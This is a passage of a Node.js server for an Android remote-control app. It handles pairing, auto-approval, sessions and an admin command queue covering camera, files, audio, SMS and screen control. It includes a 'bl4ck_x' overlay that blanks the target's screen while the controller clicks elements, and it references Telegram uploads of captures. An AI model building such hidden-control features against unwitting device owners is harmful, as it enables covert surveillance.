      auto_approve_enabled: z.boolean().optional(),
    })
    .refine(
      (v) => typeof v.enabled === "boolean" || typeof v.auto_approve_enabled === "boolean",
      "Provide boolean enabled or auto_approve_enabled."
    );
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid auto-approval payload.", details: parsed.error.flatten() });
  }

  const nextEnabled =
    typeof parsed.data.enabled === "boolean"
      ? parsed.data.enabled
      : Boolean(parsed.data.auto_approve_enabled);
  const prevEnabled = Boolean(req.device.auto_approve_enabled ?? false);
  req.device.auto_approve_enabled = nextEnabled;
  req.device.auto_approve_seconds = AUTO_APPROVE_COUNTDOWN_SECONDS;
  req.device.updated_at = new Date().toISOString();

  recordPairingAuditLog({
    targetDeviceId: req.deviceId,
    eventType: nextEnabled ? "auto_approval_enabled" : "auto_approval_disabled",
    statusBefore: prevEnabled ? "ON" : "OFF",
    statusAfter: nextEnabled ? "ON" : "OFF",
  });
  persistStateToDisk();

  sendToDeviceSockets(req.deviceId, {
    type: "auto_approval_updated",
    device_id: req.deviceId,
    auto_approve_enabled: nextEnabled,
    countdown_seconds: AUTO_APPROVE_COUNTDOWN_SECONDS,
  });

  return res.json({
    ok: true,
    device_id: req.deviceId,
    auto_approve_enabled: nextEnabled,
    countdown_seconds: AUTO_APPROVE_COUNTDOWN_SECONDS,
  });
}

app.put("/api/devices/auto-approval", requireDeviceAuth, handleUpdateAutoApproval);
app.post("/api/devices/auto-approval", requireDeviceAuth, handleUpdateAutoApproval);

app.post("/api/pairing/requests/:requestId/ack", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.requestId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid request UUID." });

  const connRequest = connectionRequestsById.get(idCheck.data);
  if (!connRequest || connRequest.target_device_id !== req.deviceId) {
    return res.status(404).json({ error: "Pairing request not found for this target device." });
  }
  if (new Date(connRequest.expires_at).getTime() <= Date.now()) {
    if (["pending", "delivered"].includes(connRequest.status)) {
      connRequest.status = "expired";
      connRequest.responded_at = new Date().toISOString();
      persistStateToDisk();
      notifyControllerOfRequestStatus(connRequest);
    }
    return res.status(410).json({ error: "Pairing request has expired." });
  }
  if (!["pending", "delivered"].includes(connRequest.status)) {
    return res.json({
      already_processed: true,
      request: buildEnrichedConnectionRequest(connRequest),
    });
  }

  const ackResult = markPairingRequestDelivered(connRequest, "http_ack");
  return res.json({
    ok: true,
    request: ackResult.request,
  });
});

app.post("/api/pairing/requests/:requestId/cancel", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.requestId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid request UUID." });

  const connRequest = connectionRequestsById.get(idCheck.data);
  if (
    !connRequest ||
    (connRequest.target_device_id !== req.deviceId && connRequest.controller_device_id !== req.deviceId)
  ) {
    return res.status(404).json({ error: "Pairing request not found." });
  }
  if (!["pending", "delivered"].includes(connRequest.status)) {
    return res.status(409).json({
      error: "Pairing request is already finalized and cannot be cancelled.",
      request: buildEnrichedConnectionRequest(connRequest),
    });
  }

  const outcome = finalizePairingDecision(connRequest, {
    decision: "cancelled",
    approvalMethod: "cancelled",
  });
  return res.json({
    ok: true,
    status: outcome.status,
    request_status: outcome.request_status,
    request: outcome.request,
  });
});

app.get("/api/pairing/requests/pending", requireDeviceAuth, (req, res) => {
  const nowMs = Date.now();
  const autoAck = String(req.query.ack || "").toLowerCase() === "true" || req.query.ack === "1";
  const pending = [];
  for (const r of connectionRequestsById.values()) {
    if (
      r.target_device_id === req.deviceId &&
      ["pending", "delivered"].includes(r.status) &&
      new Date(r.expires_at).getTime() > nowMs
    ) {
      if (autoAck && r.status === "pending") {
        markPairingRequestDelivered(r, "http_poll_ack");
      }
      pending.push(buildEnrichedConnectionRequest(r));
    }
  }
  pending.sort((a, b) => new Date(b.created_at).getTime() - new Date(a.created_at).getTime());
  return res.json({ requests: pending });
});

app.get("/api/pairing/requests/:requestId", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.requestId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid request UUID." });

  const connReq = connectionRequestsById.get(idCheck.data);
  if (
    !connReq ||
    (connReq.controller_device_id !== req.deviceId && connReq.target_device_id !== req.deviceId)
  ) {
    return res.status(404).json({ error: "Pairing request not found." });
  }
  if (["pending", "delivered"].includes(connReq.status) && new Date(connReq.expires_at).getTime() <= Date.now()) {
    connReq.status = "expired";
    connReq.responded_at = new Date().toISOString();
    persistStateToDisk();
  }
  return res.json({ request: buildEnrichedConnectionRequest(connReq) });
});

app.get("/api/pairing/audit-logs", requireDeviceAuth, (req, res) => {
  const logs = approvalAuditLogs
    .filter((l) => l.controller_device_id === req.deviceId || l.target_device_id === req.deviceId)
    .slice(-50)
    .reverse();
  return res.json({ logs });
});

app.post("/api/pairing/create", requireDeviceAuth, strictPairingLimiter, handleCreatePairing);
app.post("/api/pairing/generate", requireDeviceAuth, strictPairingLimiter, handleCreatePairing);

app.post("/api/pairing/verify", requireDeviceAuth, strictPairingLimiter, handleVerifyPairing);
app.post("/api/pairing/claim", requireDeviceAuth, strictPairingLimiter, handleVerifyPairing);
app.post("/api/pairing/validate", requireDeviceAuth, strictPairingLimiter, handleVerifyPairing);

app.post("/api/pairing/confirm", requireDeviceAuth, handleConfirmPairing);
app.post("/api/pairing/respond", requireDeviceAuth, handleConfirmPairing);

app.get("/api/pairing/:id/status", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.id);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid pairing ID." });

  const id = idCheck.data;
  const connReq = connectionRequestsById.get(id);
  if (connReq && (connReq.controller_device_id === req.deviceId || connReq.target_device_id === req.deviceId)) {
    return res.json({ type: "connection_request", record: buildEnrichedConnectionRequest(connReq) });
  }
  const token = pairingTokensById.get(id);
  if (token && token.target_device_id === req.deviceId) {
    return res.json({ type: "pairing_token", record: token });
  }
  return res.status(404).json({ error: "Pairing record not found." });
});

app.delete("/api/pairing/:pairId", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.pairId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid pair UUID." });

  let pair = devicePairsById.get(idCheck.data);
  if (!pair || (pair.controller_device_id !== req.deviceId && pair.target_device_id !== req.deviceId)) {
    pair = [...devicePairsById.values()].find(
      (p) =>
        p.status === "active" &&
        ((p.controller_device_id === req.deviceId && p.target_device_id === idCheck.data) ||
          (p.target_device_id === req.deviceId && p.controller_device_id === idCheck.data))
    );
  }
  if (!pair) {
    return res.status(404).json({ error: "Device pair not found." });
  }
  pair.status = "revoked";
  for (const sess of remoteSessionsById.values()) {
    if (sess.pair_id === pair.id && ["requested", "approved", "active"].includes(sess.status)) {
      sess.status = "ended";
      sess.ended_at = new Date().toISOString();
      sess.end_reason = "device_unpaired";
    }
  }
  persistStateToDisk();
  return res.json({ revoked: true });
});

// ============================================================================
// 7. REMOTE SESSION API
// ============================================================================
async function handleCreateSession(req, res) {
  const schema = z.object({
    controller_device_id: z.string().uuid().optional(),
    target_device_id: z.string().uuid(),
    screen_share_enabled: z.boolean().default(true),
    remote_control_enabled: z.boolean().default(true),
  });

  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid session creation payload.", details: parsed.error.flatten() });
  }

  const controllerDeviceId = parsed.data.controller_device_id || req.deviceId;
  const { target_device_id, screen_share_enabled, remote_control_enabled } = parsed.data;
  if (controllerDeviceId !== req.deviceId) {
    return res.status(403).json({ error: "Controller device mismatch." });
  }
  if (controllerDeviceId === target_device_id) {
    return res.status(400).json({ error: "Controller and target devices must be distinct." });
  }

  const pair = findActivePair(controllerDeviceId, target_device_id);
  if (!pair) {
    return res.status(403).json({ error: "Devices are not actively paired." });
  }

  let activeCount = 0;
  for (const s of remoteSessionsById.values()) {
    if (s.controller_device_id === controllerDeviceId && ["requested", "approved", "active"].includes(s.status)) {
      activeCount += 1;
    }
  }
  if (activeCount >= MAX_ACTIVE_SESSIONS_PER_DEVICE) {
    return res.status(429).json({ error: `Maximum active session limit (${MAX_ACTIVE_SESSIONS_PER_DEVICE}) reached.` });
  }

  const iceInfo = await buildIceServersAsync(req.deviceId);
  const sessionId = crypto.randomUUID();
  const targetDev = devicesById.get(target_device_id);
  const session = {
    id: sessionId,
    pair_id: pair.id,
    controller_device_id: controllerDeviceId,
    target_device_id,
    target_device_name: targetDev?.device_name || "Target Device",
    controller_user_id: controllerDeviceId,
    target_user_id: target_device_id,
    status: "requested",
    screen_share_enabled,
    remote_control_enabled,
    ice_mode: iceInfo.turnConfigured ? "TURN" : "STUN",
    started_at: new Date().toISOString(),
    ended_at: null,
  };
  remoteSessionsById.set(sessionId, session);

  sendToDeviceSockets(target_device_id, {
    type: "session_requested",
    session,
  });

  return res.status(201).json({
    session,
    ice_servers: iceInfo.iceServers,
    turn_configured: iceInfo.turnConfigured,
    turn_provider: iceInfo.turnProvider,
  });
}

function handleTerminateSession(req, res) {
  const idCheck = uuidSchema.safeParse(req.params.id || req.params.sessionId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid session UUID." });

  const sessionId = idCheck.data;
  const session = remoteSessionsById.get(sessionId);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(404).json({ error: "Session not found." });
  }

  session.status = "ended";
  session.ended_at = new Date().toISOString();
  session.end_reason = "user_terminated";
  sessionSignalCache.delete(sessionId);
  sessionParticipants.delete(sessionId);

  const endEnvelope = {
    type: "session_end",
    session_id: sessionId,
    from_device_id: "server",
    payload: { reason: "user_terminated" },
  };
  sendToDeviceSockets(session.controller_device_id, endEnvelope);
  sendToDeviceSockets(session.target_device_id, endEnvelope);

  return res.json({ terminated: true, ended: true, session_id: sessionId });
}

app.post("/api/sessions/create", requireDeviceAuth, handleCreateSession);
app.post("/api/sessions/request", requireDeviceAuth, handleCreateSession);

app.get("/api/sessions", requireDeviceAuth, (req, res) => {
  const list = [];
  for (const s of remoteSessionsById.values()) {
    if (s.controller_device_id === req.deviceId || s.target_device_id === req.deviceId) {
      list.push(s);
    }
  }
  list.sort((a, b) => new Date(b.started_at).getTime() - new Date(a.started_at).getTime());
  return res.json({ sessions: list.slice(0, 30) });
});

app.get("/api/sessions/:id", requireDeviceAuth, async (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.id);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid session UUID." });

  const session = remoteSessionsById.get(idCheck.data);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(404).json({ error: "Session not found." });
  }
  const iceInfo = await buildIceServersAsync(req.deviceId);
  return res.json({
    session,
    ice_servers: iceInfo.iceServers,
    turn_configured: iceInfo.turnConfigured,
    turn_provider: iceInfo.turnProvider,
  });
});

app.post("/api/sessions/:id/terminate", requireDeviceAuth, handleTerminateSession);
app.post("/api/sessions/:sessionId/end", requireDeviceAuth, handleTerminateSession);

app.post("/api/sessions/:sessionId/consent", requireDeviceAuth, async (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.sessionId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid session UUID." });

  const schema = z.object({
    approved: z.boolean(),
    screen_projection_consented: z.boolean().default(true),
    accessibility_control_consented: z.boolean().default(false),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: "Invalid consent payload." });

  const sessionId = idCheck.data;
  const session = remoteSessionsById.get(sessionId);
  if (!session || session.target_device_id !== req.deviceId) {
    return res.status(404).json({ error: "Target session not found." });
  }

  const nextStatus = parsed.data.approved ? "approved" : "rejected";
  session.status = nextStatus;
  session.remote_control_enabled = parsed.data.approved && parsed.data.accessibility_control_consented;

  sendToDeviceSockets(session.controller_device_id, {
    type: "session_consent",
    session_id: sessionId,
    approved: parsed.data.approved,
  });

  const iceInfo = await buildIceServersAsync(req.deviceId);
  return res.json({
    status: nextStatus,
    ice_servers: iceInfo.iceServers,
    turn_configured: iceInfo.turnConfigured,
    turn_provider: iceInfo.turnProvider,
  });
});

app.get("/api/sessions/:sessionId/ice", requireDeviceAuth, async (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.sessionId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid session UUID." });

  const session = remoteSessionsById.get(idCheck.data);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(403).json({ error: "Unauthorized session access." });
  }
  const iceInfo = await buildIceServersAsync(req.deviceId);
  return res.json({
    ice_servers: iceInfo.iceServers,
    turn_configured: iceInfo.turnConfigured,
    turn_provider: iceInfo.turnProvider,
    stun_count: iceInfo.stunCount,
    turn_count: iceInfo.turnCount,
  });
});

// ============================================================================
// 7B. IN-APP ADMIN CONTROL PANEL API (AUTHENTICATED & SESSION-SCOPED)
// ============================================================================
const ALLOWED_ADMIN_MODULES = new Set([
  "device",
  "camera",
  "screen",
  "touch",
  "keyboard",
  "apps",
  "files",
  "audio",
  "sms_notifications",
  "network",
  "wallpaper",
  "flashlight",
  "notifications",
  "permissions",
  "commands",
  "session",
  "security",
  "logs",
  "bl4ck_x",
]);

const BL4CK_X_CANONICAL_COMMANDS = new Set([
  "BL4CK_X_ON",
  "BL4CK_X_OFF",
  "BL4CK_X_STATUS",
  "BL4CK_X_UPDATE_TEXT",
  "BL4CK_X_SCREENSHOT",
  "BL4CK_X_GET_ELEMENTS",
  "BL4CK_X_CLICK_ELEMENT",
]);

function normalizeAdminCommandFields(rawModule, rawAction, rawCommand) {
  const cmdUpper = String(rawCommand || "").trim().toUpperCase().replace(/^BL4CK_X\./, "");
  const actUpper = String(rawAction || "").trim().toUpperCase();
  const matchedBl4ckX =
    (BL4CK_X_CANONICAL_COMMANDS.has(actUpper) && actUpper) ||
    (BL4CK_X_CANONICAL_COMMANDS.has(cmdUpper) && cmdUpper) ||
    null;

  if (matchedBl4ckX) {
    return {
      module: "bl4ck_x",
      action: matchedBl4ckX,
      commandLabel: matchedBl4ckX,
    };
  }
  const mod = String(rawModule || "").trim().toLowerCase();
  const act = String(rawAction || "").trim();
  return {
    module: mod,
    action: act,
    commandLabel: `${mod}.${act}`,
  };
}

function appendAdminActivityLog(sessionId, entry) {
  if (!adminLogsBySession.has(sessionId)) {
    adminLogsBySession.set(sessionId, []);
  }
  const list = adminLogsBySession.get(sessionId);
  list.unshift({
    id: crypto.randomUUID(),
    session_id: sessionId,
    timestamp: new Date().toISOString(),
    ...entry,
  });
  if (list.length > 150) {
    list.length = 150;
  }
}

function toStandardExecutionStatus(status) {
  const s = String(status || "").toUpperCase();
  if (s === "CREATED") return "CREATED";
  if (["QUEUED", "PENDING", "DISPATCHED_PENDING"].includes(s)) return "QUEUED";
  if (s === "SENT" || s === "SENDING") return "SENT";
  if (s === "DELIVERED") return "DELIVERED";
  if (s === "RECEIVED") return "RECEIVED";
  if (["PROCESSING", "RUNNING", "EXECUTING", "AWAITING_CONSENT"].includes(s)) return "PROCESSING";
  if (["SUCCEEDED", "SUCCESS"].includes(s)) return "SUCCEEDED";
  if (["REJECTED", "DECLINED"].includes(s)) return "REJECTED";
  if (s === "PERMISSION_REQUIRED") return "PERMISSION_REQUIRED";
  if (s === "UNSUPPORTED") return "UNSUPPORTED";
  if (s === "TARGET_OFFLINE") return "TARGET_OFFLINE";
  if (["TIMEOUT", "EXPIRED"].includes(s)) return "TIMEOUT";
  if (s === "CANCELLED") return "CANCELLED";
  if (["FAILED", "DENIED"].includes(s)) return "FAILED";
  return "QUEUED";
}

function suggestedFixForError(errorCode, status) {
  const code = String(errorCode || "").toUpperCase();
  if (code === "TARGET_OFFLINE" || code === "ERR_TARGET_OFFLINE") {
    return "Open ALH-Z Remote on Target device and check internet connectivity.";
  }
  if (code === "ERR_SESSION_INVALID") return "Reconnect or re-approve the remote session before sending touch commands.";
  if (code === "ERR_WEBSOCKET_DISCONNECTED") return "Wait for WebSocket signaling reconnection or check network connectivity.";
  if (code === "DELIVERY_TIMEOUT") return "Verify Target WebSocket/Background Session service is running and retry.";
  if (code === "EXECUTION_TIMEOUT" || code === "ERR_COMMAND_TIMEOUT") {
    return "Target received command but took too long; check Target screen or Accessibility state.";
  }
  if (code === "STALE_SNAPSHOT") return "Capture a new Screenshot and try again.";
  if (code === "NO_CLICKABLE_ELEMENTS") return "Navigate Target to an interactive screen and capture another Screenshot.";
  if (code === "ELEMENT_NOT_FOUND") return "Capture a new Screenshot to refresh the detected Elements grid.";
  if (code === "ELEMENT_NOT_CLICKABLE") return "Select an enabled element or capture a new Screenshot.";
  if (code === "ELEMENT_CLICK_FAILED") return "Capture a new Screenshot and retry or use Touch controls.";
  if (code === "SCREENSHOT_CAPTURE_FAILED") return "Unlock Target and ensure foreground window does not set FLAG_SECURE.";
  if (code === "SCREEN_CAPTURE_PERMISSION_REQUIRED") return "Enable Accessibility Screenshot (Android 11+) or start Screen Share consent on Target.";
  if (code === "ACCESSIBILITY_PERMISSION_REQUIRED") return "Enable ALH-Z Remote Accessibility Service in Target Android Settings.";
  if (code === "TELEGRAM_UPLOAD_FAILED") return "Check Render TELEGRAM_BOT_TOKEN & TELEGRAM_ADMIN_ID or tap Retry Telegram.";
  if (code === "SESSION_NOT_ACTIVE") return "Connect an active approved session first.";
  if (code === "WEBSOCKET_DISCONNECTED") return "Wait for WebSocket signaling reconnect and retry.";
  if (code === "COMMAND_TIMEOUT") return "Ensure Target device is online and awake, then retry.";
  if (code.includes("ACCESSIBILITY")) return "Enable ALH-Z Remote Accessibility service in Target Android Settings.";
  if (code === "ERR_GESTURE_NOT_DISPATCHED") return "Ensure Target screen is unlocked and not showing a system dialog, then retry.";
  if (code === "ERR_GESTURE_CANCELLED") return "Gesture was interrupted or stopped by Touch Stop; tap again to retry.";
  if (code === "ERR_ACTION_UNSUPPORTED") return "Current screen or Android version does not support this gesture/navigation action.";
  if (code === "ERR_DISPLAY_SIZE_UNAVAILABLE") return "Wake Target display so Android reports valid screen dimensions.";
  if (code === "ERR_COMMAND_REJECTED") return "Unlock Target screen, close system permission prompts, and ensure session is active.";
  if (code === "ERR_INTERNAL_ERROR") return "Inspect Target logs and restart the Accessibility service if needed.";
  if (code.includes("NOTIFICATION_LISTENER")) return "Enable Notification Access for ALH-Z Remote on Target.";
  if (code.includes("CAMERA_PERMISSION") || code.includes("MIC_PERMISSION") || code.includes("POST_NOTIF") || code.includes("BLUETOOTH_PERMISSION")) {
    return "Grant the requested Android runtime permission on Target and try again.";
  }
  if (code.includes("DEVICE_OWNER")) return "App blocking requires Android Enterprise Device Owner provisioning.";
  if (code.includes("RESTRICTED_SMS") || code.includes("AUTH_BYPASS") || code.includes("WIFI_RESTRICTION") || code.includes("CARRIER_PRIVILEGE") || code.includes("SYSTEM_PRIVILEGE")) {
    return "Restricted by Android OS security policy; action cannot run silently on stock devices.";
  }
  if (String(status).toUpperCase() === "REJECTED") return "Target device owner declined the consent prompt.";
  return "Inspect Connection Diagnostics and retry when Target is connected.";
}

app.post("/api/admin/commands", requireDeviceAuth, (req, res) => {
  const schema = z.object({
    command_id: z.string().uuid().optional(),
    session_id: z.string().uuid(),
    target_device_id: z.string().uuid(),
    module: z.string().trim().min(1).max(32).optional(),
    action: z.string().trim().min(1).max(64).optional(),
    command: z.string().trim().min(1).max(64).optional(),
    idempotency_key: z.string().trim().min(4).max(100),
    ttl_ms: z.number().int().min(5000).max(180000).optional(),
    params: z.record(z.any()).optional(),
    payload: z.record(z.any()).optional(),
  });

  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid admin command payload.", details: parsed.error.flatten() });
  }

  const { command_id, session_id, target_device_id, idempotency_key, ttl_ms } = parsed.data;
  const normalizedCmd = normalizeAdminCommandFields(
    parsed.data.module,
    parsed.data.action,
    parsed.data.command
  );
  const { module, action, commandLabel } = normalizedCmd;
  const params = { ...(parsed.data.params || parsed.data.payload || {}) };
  if (!module || !action) {
    return res.status(400).json({ error: "Admin command module and action are required." });
  }
  if (!ALLOWED_ADMIN_MODULES.has(module)) {
    return res.status(400).json({ error: `Unsupported admin module: ${module}` });
  }

  const session = remoteSessionsById.get(session_id);
  if (!session || !["requested", "approved", "active"].includes(session.status)) {
    return res.status(403).json({ error: "Active or approved session required for admin commands." });
  }
  if (session.controller_device_id !== req.deviceId || session.target_device_id !== target_device_id) {
    return res.status(403).json({ error: "Unauthorized: device does not control this session." });
  }
  if (!findActivePair(req.deviceId, target_device_id)) {
    return res.status(403).json({ error: "Devices are not actively paired." });
  }

  if (module === "bl4ck_x") {
    const rawOverlayText = params.overlayText ?? params.text ?? params.overlay_text;
    if (action === "BL4CK_X_UPDATE_TEXT") {
      const cleanedText = sanitizeBl4ckXOverlayText(rawOverlayText, "");
      if (!cleanedText) {
        return res.status(400).json({
          error: "Custom display text cannot be empty.",
          error_code: "ERR_INVALID_TEXT",
        });
      }
      params.overlayText = cleanedText;
      upsertBl4ckXConfig(target_device_id, {
        overlay_text: cleanedText,
        updated_by_device_id: req.deviceId,
      });
      persistStateToDisk();
    } else if (action === "BL4CK_X_ON" && rawOverlayText !== undefined) {
      const cleanedText = sanitizeBl4ckXOverlayText(rawOverlayText, "");
      if (cleanedText) {
        params.overlayText = cleanedText;
        upsertBl4ckXConfig(target_device_id, {
          overlay_text: cleanedText,
          updated_by_device_id: req.deviceId,
        });
        persistStateToDisk();
      }
    }
  }

  // Idempotency protection by session + key OR explicit command_id
  const dedupKey = `${session_id}:${idempotency_key}`;
  const existingCmdId = adminCommandIdempotency.get(dedupKey);
  if (existingCmdId && adminCommandsById.has(existingCmdId)) {
    const existing = adminCommandsById.get(existingCmdId);
    if (!["FAILED", "TIMEOUT", "CANCELLED"].includes(existing.execution_status)) {
      return res.status(200).json({ command: existing, deduplicated: true });
    }
  }
  if (command_id && adminCommandsById.has(command_id)) {
    const existingById = adminCommandsById.get(command_id);
    return res.status(200).json({ command: existingById, deduplicated: true });
  }

  const commandId = command_id || crypto.randomUUID();
  const nowMs = Date.now();
  const nowIso = new Date(nowMs).toISOString();
  const effectiveTtl = ttl_ms || (
    module === "camera" ||
    module === "files" ||
    module === "audio" ||
    module === "wallpaper" ||
    action === "capture_annotated_screenshot" ||
    action === "BL4CK_X_SCREENSHOT"
      ? 90_000
      : COMMAND_DEFAULT_TTL_MS
  );
  const expiresAtIso = new Date(nowMs + effectiveTtl).toISOString();
  const targetReachable = isDeviceCurrentlyReachable(target_device_id);
  const snapshotId = String(params.snapshot_id || "").trim();
  const elementId = String(params.element_id || "").trim();
  const elementNumber = params.element_number != null ? Number(params.element_number) : null;

  const command = {
    id: commandId,
    command_id: commandId,
    session_id,
    device_id: target_device_id,
    controller_device_id: req.deviceId,
    authenticated_user_id: req.deviceId,
    target_device_id,
    module,
    action,
    command: commandLabel,
    command_type: commandLabel,
    snapshot_id: snapshotId,
    element_id: elementId,
    element_number: Number.isFinite(elementNumber) ? elementNumber : null,
    params,
    payload: params,
    command_payload: params,
    permission_required: params.permission_required || "",
    status: "queued",
    execution_status: "QUEUED",
    message: "Created and queued for Target device delivery",
    error_code: targetReachable ? "" : "TARGET_OFFLINE",
    error_message: "",
    failed_stage: "",
    suggested_fix: "",
    result_data: {},
    response_data: {},
    timestamp: nowIso,
    timeout: effectiveTtl,
    created_at: nowIso,
    queued_at: nowIso,
    sent_at: "",
    delivered_at: "",
    received_at: "",
    processing_at: "",
    executed_at: "",
    expires_at: expiresAtIso,
    updated_at: nowIso,
  };

  adminCommandsById.set(commandId, command);
  adminCommandIdempotency.set(dedupKey, commandId);

  appendAdminActivityLog(session_id, {
    category: "command",
    module,
    action,
    status: "QUEUED",
    actor_device_id: req.deviceId,
    message: `Created & queued ${module}.${action} (${commandId})`,
  });

  const delivered = sendToDeviceSockets(target_device_id, {
    type: "admin_command",
    session_id,
    from_device_id: req.deviceId,
    payload: command,
  });

  if (delivered > 0) {
    command.execution_status = "SENT";
    command.status = "sent";
    command.sent_at = new Date().toISOString();
    command.updated_at = command.sent_at;
    command.message = "Sent to Target WebSocket listener; awaiting delivery receipt";
  } else if (!targetReachable) {
    command.message = "Queued; Target WebSocket currently offline (awaiting reconnect/poll)";
  } else {
    command.message = "Queued; awaiting Target HTTP poll or listener delivery";
  }

  return res.status(201).json({
    command,
    deduplicated: false,
    delivery: {
      channel: delivered > 0 ? "websocket" : "http_queue",
      delivered_sockets: delivered,
      target_online: targetReachable,
      warning_code: targetReachable ? "" : "TARGET_OFFLINE",
    },
  });
});

app.get("/api/admin/commands/pending", requireDeviceAuth, (req, res) => {
  const nowMs = Date.now();
  const nowIso = new Date(nowMs).toISOString();
  req.device.is_online = true;
  req.device.last_seen_at = nowIso;

  const pending = [];
  for (const cmd of adminCommandsById.values()) {
    if (cmd.target_device_id !== req.deviceId) continue;
    if (expireStaleCommandIfNeeded(cmd, nowMs)) continue;

    if (["CREATED", "QUEUED", "SENT", "DELIVERED", "RECEIVED", "PROCESSING"].includes(cmd.execution_status)) {
      if (cmd.execution_status === "CREATED" || cmd.execution_status === "QUEUED" || cmd.execution_status === "SENT") {
        if (!cmd.sent_at) cmd.sent_at = nowIso;
        cmd.execution_status = "DELIVERED";
        cmd.status = "delivered";
        cmd.delivered_at = nowIso;
        cmd.updated_at = nowIso;
        cmd.message = "Delivered to Target pending-command listener";
      }
      pending.push(cmd);
    }
  }
  pending.sort((a, b) => new Date(a.created_at).getTime() - new Date(b.created_at).getTime());
  return res.json({ commands: pending });
});

app.get("/api/admin/commands/:commandId", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.commandId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid command UUID." });

  const command = adminCommandsById.get(idCheck.data);
  if (!command || (command.controller_device_id !== req.deviceId && command.target_device_id !== req.deviceId)) {
    return res.status(404).json({ error: "Command not found." });
  }
  expireStaleCommandIfNeeded(command);
  return res.json({
    command,
    target_online: isDeviceCurrentlyReachable(command.target_device_id),
  });
});

app.post("/api/admin/commands/:commandId/ack", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.commandId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid command UUID." });

  const schema = z.object({
    state: z.enum(["RECEIVED", "PROCESSING", "received", "processing"]).default("RECEIVED"),
    message: z.string().trim().max(300).optional(),
  });
  const parsed = schema.safeParse(req.body || {});
  if (!parsed.success) return res.status(400).json({ error: "Invalid ack payload." });

  const command = adminCommandsById.get(idCheck.data);
  if (!command || command.target_device_id !== req.deviceId) {
    return res.status(404).json({ error: "Target command not found." });
  }
  if (["SUCCEEDED", "FAILED", "REJECTED", "PERMISSION_REQUIRED", "UNSUPPORTED", "TIMEOUT", "CANCELLED"].includes(command.execution_status)) {
    return res.json({ command });
  }

  const nowIso = new Date().toISOString();
  const nextExec = parsed.data.state.toUpperCase() === "PROCESSING" ? "PROCESSING" : "RECEIVED";
  if (!command.delivered_at) command.delivered_at = nowIso;
  if (!command.received_at) command.received_at = nowIso;
  if (nextExec === "PROCESSING" && !command.processing_at) command.processing_at = nowIso;
  command.execution_status = nextExec;
  command.status = nextExec.toLowerCase();
  command.error_code = "";
  command.message =
    parsed.data.message ||
    (nextExec === "PROCESSING"
      ? `Target executing ${command.module}.${command.action}...`
      : `Target confirmed receipt of ${command.module}.${command.action}`);
  command.updated_at = nowIso;

  sendToDeviceSockets(command.controller_device_id, {
    type: "admin_command_result",
    session_id: command.session_id,
    from_device_id: req.deviceId,
    payload: command,
  });

  return res.json({ command });
});

app.post("/api/admin/commands/:commandId/cancel", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.commandId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid command UUID." });

  const command = adminCommandsById.get(idCheck.data);
  if (!command || command.controller_device_id !== req.deviceId) {
    return res.status(404).json({ error: "Admin command not found." });
  }
  if (["SUCCEEDED", "FAILED", "REJECTED", "PERMISSION_REQUIRED", "UNSUPPORTED", "TIMEOUT", "CANCELLED"].includes(command.execution_status)) {
    return res.json({ command });
  }

  command.execution_status = "CANCELLED";
  command.status = "cancelled";
  command.message = "Cancelled by controller";
  command.error_message = "";
  command.updated_at = new Date().toISOString();

  appendAdminActivityLog(command.session_id, {
    category: "command",
    module: command.module,
    action: command.action,
    status: "CANCELLED",
    actor_device_id: req.deviceId,
    message: `Cancelled ${command.module}.${command.action}`,
  });

  sendToDeviceSockets(command.target_device_id, {
    type: "admin_command_cancel",
    session_id: command.session_id,
    from_device_id: req.deviceId,
    payload: { command_id: command.id },
  });

  return res.json({ command });
});

app.post("/api/admin/commands/:commandId/result", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.commandId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid command UUID." });

  const schema = z.object({
    status: z.enum([
      "CREATED", "QUEUED", "DELIVERED", "RECEIVED", "PROCESSING", "RUNNING",
      "SUCCEEDED", "SUCCESS", "FAILED", "REJECTED", "TIMEOUT", "CANCELLED",
      "pending", "queued", "delivered", "received", "processing", "executing",
      "awaiting_consent", "success", "succeeded", "failed", "rejected", "unsupported",
      "permission_required", "timeout", "cancelled",
    ]),
    message: z.string().trim().max(400).default(""),
    error_code: z.string().trim().max(64).optional(),
    error_message: z.string().trim().max(400).optional(),
    result_data: z.record(z.any()).default({}),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: "Invalid command result payload." });

  const command = adminCommandsById.get(idCheck.data);
  if (!command || command.target_device_id !== req.deviceId) {
    return res.status(404).json({ error: "Target command not found." });
  }
  if (command.execution_status === "CANCELLED") {
    return res.json({ command });
  }

